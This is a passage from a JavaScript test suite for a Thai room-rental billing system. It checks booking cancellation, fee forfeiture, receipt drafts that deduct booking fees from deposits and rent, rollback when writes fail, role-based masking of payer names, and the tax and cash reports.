  const dMissing = billPayFinanceDriftCalc_([], readRows_(SHEETS.FINANCE).filter(f => f.id !== finId), readRows_(SHEETS.MOVEIN_RECEIPTS), readRows_(SHEETS.BOOKINGS));
  check('ยอดรายรับยึดค่าจองถูกแก้/หายนอกระบบ → เตือน drift (อ้างเลข RB)', [dChanged.map(d => d.issue + ':' + d.docNo), dMissing.map(d => d.issue + ':' + d.docNo)], [['changed:' + f1doc], ['missing:' + f1doc]]);
  check('ยกเลิกใบ RB ของการจองที่ยกเลิกแล้วผ่านทางทั่วไปไม่ได้ · ยกเลิกการจองแล้วเปิดใหม่ไม่ได้ · ห้องจองใหม่ได้',
    [as('movein.cancel', { id: f1.rb, reason: 'ลองยกเลิกใบหลังยกเลิกจอง' }).ok, edit(f1.id, { room: '212', tenantId: tB, expectedMoveIn: '2025-05-01', channel: 'Facebook' }).ok, bk('212', { feeSatang: 0 }).ok], [false, false, true]);

  // ---- แก้รอบตรวจขั้น 3: ร่าง RB ยกเลิกก่อนเขียนการจอง · วันที่เดียว ----
  const g1b = bk('412', { tenantId: tC, feeSatang: 25000 });
  const g1rb = rbs().filter(r => r.bookingId === g1b.data.booking.id)[0];
  const origG = updateRow_;
  updateRow_ = function (sh) { if (sh === SHEETS.BOOKINGS) throw new Error('boom'); return origG.apply(this, arguments); };
  let g1c; try { g1c = cancel(g1b.data.booking.id); } finally { updateRow_ = origG; }
  check('ยกเลิกการจอง (RB ร่าง) แล้วเขียนการจองพลาด → ร่าง RB กลับเป็นรอชำระเหมือนเดิม · การจองยัง จอง', [g1c.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, g1rb.id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, g1rb.id).cancelReason || '', rowOf(g1b.data.booking.id).status], [false, 'รอชำระ', '', 'จอง']);
  const g1ok = cancel(g1b.data.booking.id);
  check('ลองใหม่ สำเร็จ: ร่างถูกยกเลิก · การจองยกเลิก', [g1ok.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, g1rb.id).status, rowOf(g1b.data.booking.id).status], [true, 'ยกเลิก', 'ยกเลิก']);
  // ร่างค้างของการจองที่ยกเลิกแล้ว (สร้างด้วยมือ) → movein.cancel เก็บกวาดได้ · ใบที่ออกแล้วยังยกเลิกผ่านทางนี้ไม่ได้
  const g2b = bk('412', { tenantId: tC, feeSatang: 25000 });
  const g2rb = rbs().filter(r => r.bookingId === g2b.data.booking.id)[0];
  setSt(g2b.data.booking.id, 'ยกเลิก');
  const g2c = as('movein.cancel', { id: g2rb.id, reason: 'เก็บกวาดร่างค้าง' });
  check('ร่าง RB ค้างของการจองที่ยกเลิกแล้ว → movein.cancel ยกเลิกได้', [g2c.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, g2rb.id).status], [true, 'ยกเลิก']);
  check('วันที่ยึดค่าจอง (Finance) = วันของเวลายกเลิกการจอง (แหล่งเดียวกัน)', [findRow_(SHEETS.FINANCE, f1c.data.booking.forfeitFinanceId).date === toIsoDate_(new Date(f1c.data.booking.cancelledAt))], [true]);

  // ============================================================
  console.log('\n── 2d-4. เข้าพักจากการจอง: ผูกการจอง/ใบ RB · หักค่าจอง RD/RI · ปิดบังชื่อในใบ RB · ซ่อม RB ตอนบันทึกพลาด ──');
  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.FINANCE, SHEETS.TENANCIES].forEach(clearSheet_);
  ['RB', 'RI', 'RD'].forEach(pf => ['202504', '202505'].forEach(m => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  const mkIss = (room, tid, fee, payDate) => { const b = bk(room, { tenantId: tid, feeSatang: fee, expectedMoveIn: '2025-05-01' }); const rb = rbs().filter(r => r.bookingId === b.data.booking.id)[0]; conf(rb.id, { payDate: payDate || '2025-04-20' }); return { id: b.data.booking.id, rb: rb.id }; };
  const conv = (room, bid, extra) => as('tenancy.save', { record: Object.assign({ room: room, bookingId: bid, moveInDate: '2025-05-01', contractStart: '2025-05-01', contractMonths: 12 }, extra || {}) });

  // ---- prefill ----
  const k1 = mkIss('211', tA, 100000);
  const pf1 = as('movein.prefill', { room: '211', bookingId: k1.id });
  const rbDoc = findRow_(SHEETS.MOVEIN_RECEIPTS, k1.rb).docNo;
  check('movein.prefill ด้วย bookingId: คืนข้อมูลการจอง (ผู้จอง/วันเข้าพัก/ค่าจอง) + ใบ RB ที่ออกแล้ว + ชื่อบรรทัดหักค่าจอง "หักค่าจองห้องพัก (RB… ลงวันที่ d/m/ปี พ.ศ.)" · ยังไม่มีการเข้าพัก',
    [pf1.ok, pf1.data.tenancy, pf1.data.booking && pf1.data.booking.tenantId === tA, pf1.data.booking.expectedMoveIn, pf1.data.booking.feeSatang, pf1.data.booking.rb.docNo === rbDoc, pf1.data.booking.rb.label, pf1.data.booking.deductedSatang],
    [true, null, true, '2025-05-01', 100000, true, 'หักค่าจองห้องพัก (' + rbDoc + ' ลงวันที่ 20/4/2568)', 0]);
  check('prefill ผิดเงื่อนไข: ห้องไม่ตรงกับการจอง · การจองไม่พบ · ห้องมีผู้เช่าอยู่ → error', [as('movein.prefill', { room: '212', bookingId: k1.id }).ok, as('movein.prefill', { room: '211', bookingId: 'BK-none' }).ok,
    (() => { as('tenancy.save', { record: { room: '212', tenant: { name: 'ผู้เช่าเดิม 212', phone: '0877777777' }, moveInDate: '2025-03-01', contractStart: '2025-03-01', contractMonths: 12 } }); const o = bk('212', { tenantId: tB }); const r = as('movein.prefill', { room: '212', bookingId: o.data.booking.id }); setSt(o.data.booking.id, 'ยกเลิก'); return [r.ok, /ยังมีผู้เช่าอยู่/.test(r.error || '')]; })()], [false, false, [false, true]]);
  const nTen0 = readRows_(SHEETS.TENANCIES).length;

  // ---- สร้างการเข้าพักจากการจอง ----
  const cBadRoom = conv('212', k1.id), cBadTen = conv('211', k1.id, { tenantId: tB }), cNewT = conv('211', k1.id, { tenant: { name: 'คนอื่น' } }), cNone = conv('211', 'BK-none');
  check('เข้าพักจากการจอง: ห้องไม่ตรง / ผู้เช่าไม่ใช่ผู้จอง / ผู้เช่าใหม่ / การจองไม่พบ → ปฏิเสธ · ไม่สร้างการเข้าพัก · การจองยัง จอง',
    [cBadRoom.ok, cBadTen.ok, cNewT.ok, cNone.ok, readRows_(SHEETS.TENANCIES).length === nTen0, rowOf(k1.id).status], [false, false, false, false, true, 'จอง']);
  const c1v = conv('211', k1.id);
  const ten1 = c1v.data.tenancy.id;
  check('เข้าพักจากการจอง: ผู้เช่า = ผู้จองอัตโนมัติ · การจอง → เข้าพักแล้ว + tenancyId · ใบ RB ได้ tenancyId (ยังออกแล้ว เลขเดิม) · ไม่มีคำเตือนผูกไม่สำเร็จ',
    [c1v.ok, c1v.data.tenancy.tenantId === tA, rowOf(k1.id).status, rowOf(k1.id).tenancyId === ten1, findRow_(SHEETS.MOVEIN_RECEIPTS, k1.rb).tenancyId === ten1, findRow_(SHEETS.MOVEIN_RECEIPTS, k1.rb).status, findRow_(SHEETS.MOVEIN_RECEIPTS, k1.rb).docNo === rbDoc, (c1v.data.warnings || []).filter(w => /ผูกกับการจอง/.test(w)).length],
    [true, true, 'เข้าพักแล้ว', true, true, 'ออกแล้ว', true, 0]);
  check('เข้าพักซ้ำจากการจองเดิม → ปฏิเสธ (การจองเข้าพักแล้ว · ห้องมีผู้เช่า)', [conv('211', k1.id).ok, readRows_(SHEETS.TENANCIES).filter(t => t.room === '211').length], [false, 1]);
  const upd1 = as('tenancy.save', { record: { id: ten1, bookingId: k1.id, note: 'ซ้ำ' } });
  check('ส่ง bookingId ตอนแก้การเข้าพักที่ผูกแล้ว → ทำซ้ำได้ ไม่เปลี่ยนอะไร (resumable)', [upd1.ok, rowOf(k1.id).tenancyId === ten1, rowOf(k1.id).status, readRows_(SHEETS.BOOKINGS).filter(b => b.tenancyId === ten1).length], [true, true, 'เข้าพักแล้ว', 1]);
  check('ยกเลิกใบ RB หลังเข้าพักไม่ได้ · ยกเลิกการจองหลังเข้าพักไม่ได้ · prefill ของการเข้าพักเห็นการจอง', [as('movein.cancel', { id: k1.rb, reason: 'ลองยกเลิกหลังเข้าพัก' }).ok, as('booking.cancel', { id: k1.id, reason: 'ลองยกเลิก', refundSatang: 0, expectUpdatedAt: rowOf(k1.id).updatedAt }).ok,
    (r => [r.data.booking && r.data.booking.id === k1.id, r.data.booking && r.data.booking.rb && r.data.booking.rb.amountSatang])(as('movein.prefill', { tenancyId: ten1 }))], [false, false, [true, 100000]]);

  // ---- หักค่าจอง: RD (เงินประกัน > ค่าจอง) ----
  const lbl = pf1.data.booking.rb.label;
  const rd1 = as('movein.draft.save', { record: { tenancyId: ten1, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 350000 }, { key: 'booking_deduct', label: lbl, satang: -100000 }] } });
  check('RD: เงินประกัน 3,500 หักค่าจอง 1,000 → ยอดสุทธิ 2,500 ไม่ติดลบ · บรรทัด booking_deduct ตามชื่อ', [rd1.ok, rd1.data.receipt.amountSatang, rd1.data.receipt.lines.filter(l => l.key === 'booking_deduct')[0].label], [true, 250000, lbl]);
  const rdOver = as('movein.draft.save', { record: { id: rd1.data.receipt.id, lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 350000 }, { key: 'booking_deduct', label: lbl, satang: -100001 }] }, expectUpdatedAt: rd1.data.receipt.updatedAt });
  check('หักเกินค่าจองที่รับไว้ → ปฏิเสธ · ร่างไม่เปลี่ยน', [rdOver.ok, /เกินค่าจองที่รับไว้/.test(rdOver.error || ''), findRow_(SHEETS.MOVEIN_RECEIPTS, rd1.data.receipt.id).amountSatang], [false, true, 250000]);
  const prAfter = as('movein.prefill', { tenancyId: ten1 });
  check('prefill นับยอดที่หักไปแล้วใน RD = 1,000 (RI ไม่ต้องหักเพิ่ม)', prAfter.data.booking.deductedSatang, 100000);
  const riNo = as('movein.draft.save', { record: { tenancyId: ten1, kind: 'RI', lines: [{ key: 'rent', label: 'ค่าเช่า', satang: 300000 }, { key: 'booking_deduct', label: lbl, satang: -1 }] } });
  check('RD หักเต็มแล้ว: ใบ RI หักเพิ่มอีกไม่ได้ (รวมเกินค่าจอง)', [riNo.ok, /เกินค่าจองที่รับไว้/.test(riNo.error || '')], [false, true]);
  const rdC = conf(rd1.data.receipt.id, { payDate: '2025-05-01' });
  check('ยืนยัน RD ที่มีบรรทัดหักค่าจอง → ออกเลข RD · ไม่ลง Finance · เงินประกันในสัญญา = ยอดเงินประกันรวม (ไม่หักค่าจอง)', [rdC.ok, /^RD202505/.test(rdC.data.receipt.docNo), readRows_(SHEETS.FINANCE).length, findRow_(SHEETS.TENANCIES, ten1).depositSatang], [true, true, 0, 350000]);

  // ---- ค่าจอง > เงินประกัน: ส่วนเกินหักใน RI ----
  const k2 = mkIss('212', tB, 500000);
  const ten212 = readRows_(SHEETS.TENANCIES).filter(t => t.room === '212')[0];
  as('tenancy.end', { id: ten212.id, moveOutDate: todayIso_(), reason: 'ล้างสำหรับทดสอบ' });
  const c2v = conv('212', k2.id, { moveInDate: '2025-05-03', contractStart: '2025-05-03' });
  const ten2 = c2v.data.tenancy.id;
  const lbl2 = 'หักค่าจองห้องพัก (' + findRow_(SHEETS.MOVEIN_RECEIPTS, k2.rb).docNo + ' ลงวันที่ 20/4/2568)';
  const rd2 = as('movein.draft.save', { record: { tenancyId: ten2, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'booking_deduct', label: lbl2, satang: -300000 }] } });
  const pr2 = as('movein.prefill', { tenancyId: ten2 });
  check('ค่าจอง 5,000 > เงินประกัน 3,000: RD หัก 3,000 (สุทธิ 0 · ร่างได้) · เหลือต้องหักใน RI = 2,000', [c2v.ok, rd2.ok, rd2.data.receipt.amountSatang, pr2.data.booking.rb.amountSatang - pr2.data.booking.deductedSatang], [true, true, 0, 200000]);
  const ri2 = as('movein.draft.save', { record: { tenancyId: ten2, kind: 'RI', lines: [{ key: 'rent', label: 'ค่าเช่าเดือนแรก', satang: 350000 }, { key: 'booking_deduct', label: lbl2, satang: -200000 }] } });
  const ri2neg = as('movein.draft.save', { record: { tenancyId: readRows_(SHEETS.TENANCIES).filter(t => t.id === ten2)[0].id, kind: 'RI', lines: [{ key: 'rent', label: 'x', satang: 100000 }, { key: 'booking_deduct', label: lbl2, satang: -200000 }] } });
  check('RI หักส่วนที่เหลือ 2,000 → สุทธิ 1,500 · ซ้ำ/ยอดรวมติดลบถูกปฏิเสธ', [ri2.ok, ri2.data.receipt.amountSatang, ri2neg.ok], [true, 150000, false]);

  // ---- ไม่ได้รับค่าจอง (RB ร่าง) → เข้าพักแล้วร่างถูกยกเลิก · หักไม่ได้ ----
  const k3b = bk('214', { tenantId: tC, feeSatang: 40000, expectedMoveIn: '2025-05-01' });
  const rb3 = rbs().filter(r => r.bookingId === k3b.data.booking.id)[0];
  const c3v = conv('214', k3b.data.booking.id);
  const rd3 = as('movein.draft.save', { record: { tenancyId: c3v.data.tenancy.id, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'booking_deduct', label: 'หักค่าจองห้องพัก', satang: -40000 }] } });
  const pr3 = as('movein.prefill', { tenancyId: c3v.data.tenancy.id });
  check('RB ยังเป็นร่างตอนเข้าพัก: ร่าง RB ถูกยกเลิก (ไม่มีเลข) · ไม่มีใบ RB ที่ออกแล้ว → หักค่าจองไม่ได้ · prefill ไม่มีข้อมูลหัก',
    [c3v.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, rb3.id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, rb3.id).docNo, rowOf(k3b.data.booking.id).status, rd3.ok, /ยังไม่มีใบเสร็จค่าจองที่ออกแล้ว/.test(rd3.error || ''), pr3.data.booking.rb],
    [true, 'ยกเลิก', '', 'เข้าพักแล้ว', false, true, null]);
  const rd3ok = as('movein.draft.save', { record: { tenancyId: c3v.data.tenancy.id, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }] } });
  check('เข้าพักไม่ผ่านการจอง: การเข้าพักที่ไม่ได้มาจากการจองหักค่าจองไม่ได้ (ไม่มีการจองให้หัก) · บรรทัดหักค่าจองที่เป็นบวกก็ไม่ได้',
    [rd3ok.ok, (() => { const t = as('tenancy.save', { record: { room: '311', tenant: { name: 'ผู้เช่าตรง 311' }, moveInDate: '2025-05-01', contractStart: '2025-05-01', contractMonths: 12 } }).data.tenancy.id; return as('movein.draft.save', { record: { tenancyId: t, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'booking_deduct', label: 'หักค่าจองห้องพัก', satang: -50000 }] } }).ok; })()], [true, false]);

  // ---- ล้มระหว่างผูก: เตือน ไม่ล้มทั้งการเข้าพัก · ผูกซ้ำได้ภายหลัง ----
  const k5 = mkIss('315', tA, 30000);
  const origUp5 = updateRow_;
  updateRow_ = function (sh) { if (sh === SHEETS.BOOKINGS) throw new Error('boom'); return origUp5.apply(this, arguments); };
  let c5; try { c5 = conv('315', k5.id); } finally { updateRow_ = origUp5; }
  check('ผูกการจองพลาดหลังสร้างการเข้าพัก: การเข้าพักสำเร็จ + คำเตือน · การจองยัง จอง', [c5.ok, (c5.data.warnings || []).filter(w => /ผูกกับการจองไม่สำเร็จ/.test(w)).length, rowOf(k5.id).status], [true, 1, 'จอง']);
  const c5h = as('tenancy.save', { record: { id: c5.data.tenancy.id, bookingId: k5.id } });
  check('ผูกซ้ำตอนบันทึกขั้นสัญญา สำเร็จ: การจอง → เข้าพักแล้ว · tenancyId ถูกต้อง · RB ผูกการเข้าพัก', [c5h.ok, rowOf(k5.id).status, rowOf(k5.id).tenancyId === c5.data.tenancy.id, findRow_(SHEETS.MOVEIN_RECEIPTS, k5.rb).tenancyId === c5.data.tenancy.id], [true, 'เข้าพักแล้ว', true, true]);
  check('ผูกการจองของห้องอื่น/ผู้เช่าอื่นตอนแก้ → ปฏิเสธ', as('tenancy.save', { record: { id: c5.data.tenancy.id, bookingId: k2.id } }).ok, false);

  // ---- (a) ปิดบังชื่อผู้จองในใบ RB ----
  const k6 = mkIss('316', tA, 20000);
  const rl6a = as('movein.list', { bookingId: k6.id }), rl6e = ed('movein.list', { bookingId: k6.id }), rl6v = vw('movein.list', { bookingId: k6.id });
  const bg6a = as('booking.get', { id: k6.id }), bg6e = ed('booking.get', { id: k6.id });
  const dc6a = as('movein.doc', { ids: [k6.rb] }), dc6e = ed('movein.doc', { ids: [k6.rb] });
  const fullName = 'ผู้จองเอ ทดสอบ';
  check('(a) ชื่อผู้จองในใบ RB: ผู้ดูแลเห็นเต็ม · ผู้แก้ไขเห็นชื่อย่อ (movein.list/booking.get/movein.doc) · ผู้ดูอย่างเดียวไม่เห็นชื่อ',
    [rl6a.data.receipts[0].payer, rl6e.data.receipts[0].payer !== fullName && rl6e.data.receipts[0].payer !== '', rl6v.data.receipts[0].payer, bg6a.data.receipts[0].payer, bg6e.data.receipts[0].payer !== fullName && bg6e.data.receipts[0].payer !== '',
      dc6a.data.receipts[0].payer, dc6a.data.receipts[0].tenant, dc6e.data.receipts[0].payer !== fullName, dc6e.data.receipts[0].tenant !== fullName],
    [fullName, true, '', fullName, true, fullName, fullName, true, true]);

  // ---- (b) ร่าง RB รับวันที่จองใหม่ ----
  const k7 = bk('411', { tenantId: tB, feeSatang: 10000, bookedAt: '2025-04-01', expectedMoveIn: '2025-06-01' });
  const rb7 = () => rbs().filter(r => r.bookingId === k7.data.booking.id && r.status === 'รอชำระ')[0];
  const d7a = rb7().payDate;
  edit(k7.data.booking.id, { room: '411', tenantId: tB, bookedAt: '2025-04-05', expectedMoveIn: '2025-06-01', channel: 'Facebook', feeSatang: 20000 });
  check('(b) แก้วันที่จองขณะ RB ยังเป็นร่าง → วันที่รับเงินในร่างตามวันที่จองใหม่ · วันอนาคต = ว่าง', [d7a, rb7().payDate, (() => { edit(k7.data.booking.id, { room: '411', tenantId: tB, bookedAt: '2999-01-01', expectedMoveIn: '2999-06-01', channel: 'Facebook', feeSatang: 20000 }); return rb7().payDate; })()], ['2025-04-01', '2025-04-05', '']);

  // ---- (c) บันทึกการจองพลาด → ร่าง RB กลับสภาพเดิม ----
  const before7 = JSON.stringify(rb7());
  const origUp7 = updateRow_;
  updateRow_ = function (sh) { if (sh === SHEETS.BOOKINGS) throw new Error('boom'); return origUp7.apply(this, arguments); };
  let e7; try { e7 = edit(k7.data.booking.id, { room: '411', tenantId: tB, bookedAt: '2025-04-09', expectedMoveIn: '2999-06-01', channel: 'Facebook', feeSatang: 55000 }); } finally { updateRow_ = origUp7; }
  const e7z = (() => { updateRow_ = function (sh) { if (sh === SHEETS.BOOKINGS) throw new Error('boom'); return origUp7.apply(this, arguments); }; try { return edit(k7.data.booking.id, { room: '411', tenantId: tB, bookedAt: '2025-04-09', expectedMoveIn: '2999-06-01', channel: 'Facebook', feeSatang: 0 }); } finally { updateRow_ = origUp7; } })();
  check('(c) บันทึกการจองพลาด (ค่าจองแก้/ตั้ง 0) → ร่าง RB กลับเป็นแบบเดิมทุกช่อง (ยอด/สถานะ/วันที่)', [e7.ok, e7z.ok, JSON.stringify(rb7()) === before7, rbs().filter(r => r.bookingId === k7.data.booking.id && r.status === 'รอชำระ').length], [false, false, true, 1]);

  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.FINANCE, SHEETS.TENANCIES].forEach(clearSheet_);

  // ============================================================
  console.log('\n── 2d-5. ค่าจองกับรายรับ: RD ยอดรวม · RI ลงรายรับก่อนหักค่าจอง · ผูก RB ก่อน · ปฏิทิน ──');
  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.FINANCE, SHEETS.TENANCIES].forEach(clearSheet_);
  ['RB', 'RI', 'RD'].forEach(pf => ['202504', '202505'].forEach(m => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  const kk = mkIss('211', tA, 200000);
  const cc = conv('211', kk.id);
  const tt = cc.data.tenancy.id, rbN = findRow_(SHEETS.MOVEIN_RECEIPTS, kk.rb).docNo;
  const lb = 'หักค่าจองห้องพัก (' + rbN + ' ลงวันที่ 20/4/2568)';
  const rdq = as('movein.draft.save', { record: { tenancyId: tt, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'booking_deduct', label: lb, satang: -50000 }] } });
  const riq = as('movein.draft.save', { record: { tenancyId: tt, kind: 'RI', lines: [{ key: 'rent', label: 'ค่าเช่าเดือนแรก', satang: 350000 }, { key: 'booking_deduct', label: lb, satang: -150000 }] } });
  const rdqc = conf(rdq.data.receipt.id, { payDate: '2025-05-01' });
  check('RD หักค่าจอง 500: ยอดสุทธิ 2,500 · เงินประกันในสัญญา = 3,000 (รวม ไม่หักค่าจอง) · ไม่ลง Finance', [rdqc.ok, rdqc.data.receipt.amountSatang, findRow_(SHEETS.TENANCIES, tt).depositSatang, readRows_(SHEETS.FINANCE).length], [true, 250000, 300000, 0]);
  const tagsQ = fieldOptions_(SHEETS.BILL_SERVICES, 'taxTag'), exQ = tagsQ[tagsQ.length - 1];
  const txRd = billReportTaxCalc_('2025', [], [], readRows_(SHEETS.BILL_SERVICES), 0, [], rows0());
  function rows0() { return readRows_(SHEETS.MOVEIN_RECEIPTS); }
  check('รายงานภาษี/เงินสด: เงินประกันรับ = 3,000 (รวมก่อนหักค่าจอง) · RB ไม่นับเป็นรายรับ', [txRd.depositReceived.total, txRd.months[3].total, billReportCashCalc_('2025-05', [], [], rows0()).deposits.total], [300000, 0, 300000]);
  const riqc = conf(riq.data.receipt.id, { payDate: '2025-05-02' });
  const finQ = findRow_(SHEETS.FINANCE, riqc.data.receipt.financeId);
  check('RI หักค่าจอง 1,500: ยอดสุทธิรับจริง 2,000 · รายรับใน Finance = 3,500 (ก่อนหักค่าจอง) · หมายเหตุมี "รวมหักค่าจอง" + เลข RB', [riqc.ok, riqc.data.receipt.amountSatang, finQ && Number(finQ.amount), finQ && finQ.note === riqc.data.receipt.docNo + ' ห้อง 211 (รวมหักค่าจอง ' + rbN + ')'], [true, 200000, 3500, true]);
  check('ตรวจรายรับของ RI (drift) ไม่เตือนเมื่อรายรับ = ยอดก่อนหักค่าจอง · แก้ยอดนอกระบบ → เตือน changed', [billPayFinanceDriftCalc_([], readRows_(SHEETS.FINANCE), rows0(), readRows_(SHEETS.BOOKINGS)).length,
    (() => { const f = findRow_(SHEETS.FINANCE, finQ.id); updateRow_(SHEETS.FINANCE, f._row, Object.assign({}, f, { amount: 2000 })); const r = billPayFinanceDriftCalc_([], readRows_(SHEETS.FINANCE), rows0(), []).map(d => d.issue); updateRow_(SHEETS.FINANCE, findRow_(SHEETS.FINANCE, finQ.id)._row, Object.assign({}, findRow_(SHEETS.FINANCE, finQ.id), { amount: 3500 })); return r; })()], [0, ['changed']]);
  const txRi = billReportTaxCalc_('2025', [], [], readRows_(SHEETS.BILL_SERVICES), 0, [], rows0());
  check('รายงานภาษี: RI นับค่าเช่าเต็ม 3,500 (ป้ายค่าเช่า) · บรรทัดหักค่าจองไม่ถูกนำมาลบ · ไม่ระบุป้าย = 0', [txRi.months[4].groups[exQ], txRi.months[4].total, txRi.months[4].groups[BILL_RPT_UNTAGGED] || 0], [350000, 350000, 0]);
  const cashQ = billReportCashCalc_('2025-05', readRows_(SHEETS.FINANCE), [], rows0());
  check('รายงานเงินสด: รายรับ RI = 3,500 ครั้งเดียว (RB ไม่นับซ้ำ)', [cashQ.totalIn, cashQ.days.reduce((n, d) => n + d.items.length, 0)], [350000, 1]);
  const cxq = as('movein.cancel', { id: riqc.data.receipt.id, reason: 'ทดสอบยกเลิก RI ที่หักค่าจอง' });
  check('ยกเลิก RI ที่หักค่าจอง: ลบแถวรายรับ 3,500 · ใบยกเลิก เลขคงอยู่', [cxq.ok, !!findRow_(SHEETS.FINANCE, finQ.id), cxq.data.receipt.status], [true, false, 'ยกเลิก']);

  // ---- รายงาน: ค่าจองไม่นับเป็นรายรับ · ค่าจองที่ยึดอยู่ในรายงานเงินสด แต่ไม่นับเข้าเกณฑ์ VAT ----
  const mkF = mkIss('311', tB, 100000, todayIso_());
  const cF = as('booking.cancel', { id: mkF.id, reason: 'ทดสอบยึดค่าจอง', refundSatang: 40000, refundDate: todayIso_(), refundChannel: 'เงินสด', expectUpdatedAt: rowOf(mkF.id).updatedAt });
  const moF = todayIso_().slice(0, 7), yrF = todayIso_().slice(0, 4);
  const cashF = as('billReport.cash', { month: moF });
  check('รายงานเงินสด: ค่าจองรับ 1,000 · คืน 400 แสดงเป็นข้อมูลประกอบ · รายรับในตาราง = ค่าจองที่ยึด 600 ครั้งเดียว · ไม่มีเตือนรายรับคลาดเคลื่อน',
    [cF.ok, cashF.ok, cashF.data.bookingFees.total, cashF.data.bookingFees.items.length, cashF.data.bookingRefunds.total, cashF.data.bookingRefunds.items[0].channel, cashF.data.totalIn, cashF.data.totalOut, cashF.data.days.reduce((n, d) => n + d.items.length, 0), cashF.data.warnings.length],
    [true, true, 100000, 1, 40000, 'เงินสด', 60000, 0, 1, 0]);
  const taxF = as('billReport.tax', { year: yrF });
  check('รายงานภาษี: ค่าจองรับ 1,000 · ค่าจองที่ยึด 600 แสดงแยก ไม่นับในตารางรายได้และเกณฑ์ VAT · ไม่ถือว่าว่างเปล่า',
    [taxF.ok, taxF.data.bookingReceived.total, taxF.data.bookingForfeit.total, taxF.data.full.total, taxF.data.vat.counted, taxF.data.empty], [true, 100000, 60000, 0, 0, false]);
  check('รายงานภาษีปี 2025: ค่าจองรับ 2,000 (ใบ RB เดือนเมษายน) · ไม่มีค่าจองที่ยึด · เดือนอื่น 0',
    (t => [t.bookingReceived.total, t.bookingReceived.months[3], t.bookingReceived.months[4], t.bookingForfeit.total])(billReportTaxCalc_('2025', [], [], readRows_(SHEETS.BILL_SERVICES), 0, [], rows0(), readRows_(SHEETS.BOOKINGS))), [200000, 200000, 0, 0]);
  check('ผู้ที่ไม่ใช่ผู้ดูแลเรียกรายงานไม่ได้ (ค่าจองไม่รั่ว)', [ed('billReport.cash', { month: moF }).ok, ed('billReport.tax', { year: yrF }).ok], [false, false]);

  // ---- ค่าจองที่ยังไม่ได้หัก: ยืนยัน RI/RD ไม่ได้ถ้าไม่เหลือร่างอื่นรับส่วนที่เหลือ · บรรทัดหักค่าจองต้องติดลบ · ไม่มีการจอง = หักไม่ได้ ----
  const kU = mkIss('411', tA, 100000);
  const ttU = conv('411', kU.id).data.tenancy.id;
  const riU = as('movein.draft.save', { record: { tenancyId: ttU, kind: 'RI', lines: [{ key: 'rent', label: 'ค่าเช่า', satang: 300000 }] } });
  const posU = as('movein.draft.save', { record: { tenancyId: ttU, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'booking_deduct', label: 'หักค่าจองห้องพัก', satang: 50000 }] } });
  const cfU1 = conf(riU.data.receipt.id, { payDate: '2025-05-02' });
  check('ยืนยัน RI โดยไม่หักค่าจองเลยและไม่มีร่างอื่น → ปฏิเสธ บอกยอดที่ยังไม่ได้หัก 1000 บาท · บรรทัดหักค่าจองที่เป็นบวกบันทึกไม่ได้',
    [posU.ok, /ติดลบ/.test(posU.error || ''), cfU1.ok, /ค่าจองที่ยังไม่ได้หัก 1000 บาท/.test(cfU1.error || ''), findRow_(SHEETS.MOVEIN_RECEIPTS, riU.data.receipt.id).status], [false, true, false, true, 'รอชำระ']);
  const riU2 = as('movein.draft.save', { record: { id: riU.data.receipt.id, tenancyId: ttU, kind: 'RI', lines: [{ key: 'rent', label: 'ค่าเช่า', satang: 300000 }, { key: 'booking_deduct', label: 'หักค่าจองห้องพัก', satang: -40000 }] }, expectUpdatedAt: riU.data.receipt.updatedAt });
  const cfU2 = conf(riU.data.receipt.id, { payDate: '2025-05-02' });
  check('หักบางส่วน 400 แล้วยังไม่มีร่างอื่น → ปฏิเสธ บอกยอดที่เหลือ 600 บาท',
    [riU2.ok, cfU2.ok, /ค่าจองที่ยังไม่ได้หัก 600 บาท/.test(cfU2.error || '')], [true, false, true]);
  const rdU = as('movein.draft.save', { record: { tenancyId: ttU, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'booking_deduct', label: 'หักค่าจองห้องพัก', satang: -60000 }] } });
  const cfU3 = conf(riU.data.receipt.id, { payDate: '2025-05-02' }), cfU4 = conf(rdU.data.receipt.id, { payDate: '2025-05-02' });
  check('มีร่าง RD รับส่วนที่เหลือ 600 → ยืนยัน RI ได้ แล้วยืนยัน RD ได้ (หักครบ 1,000)', [rdU.ok, cfU3.ok, cfU4.ok], [true, true, true]);
  const rdCashU = billReportCashCalc_('2025-05', [], [], rows0(), []).deposits.items.filter(x => x.docNo === cfU4.data.receipt.docNo)[0] || {};
  check('รายงานเงินสด: เงินประกันรับแสดงยอดรวม 3,000 พร้อมส่วนที่หักค่าจอง 600 (ให้หน้าจอเขียน "รวมค่าจองที่หัก")', [rdCashU.satang, rdCashU.deductSatang], [300000, 60000]);
  const fF = findRow_(SHEETS.FINANCE, rowOf(mkF.id).forfeitFinanceId);
  check('วันที่ยึดค่าจอง: เก็บเป็นวันที่ไทยเดียวกับแถวรายรับ · รายงานภาษีนับเดือนตามวันที่นั้น', [rowOf(mkF.id).cancelledDate === fF.date, fF.date === todayIso_(), taxF.data.bookingForfeit.months[Number(fF.date.slice(5, 7)) - 1]], [true, true, 60000]);

  // ---- ค่าจองมากกว่าที่ RI+RD รับหักได้: ยืนยันได้ทั้งสองใบ แล้วตัดค่าจองคงเหลือที่การจอง (booking.settle) ----
  const kD = mkIss('114', tA, 1000000);
  const ttD = conv('114', kD.id).data.tenancy.id;
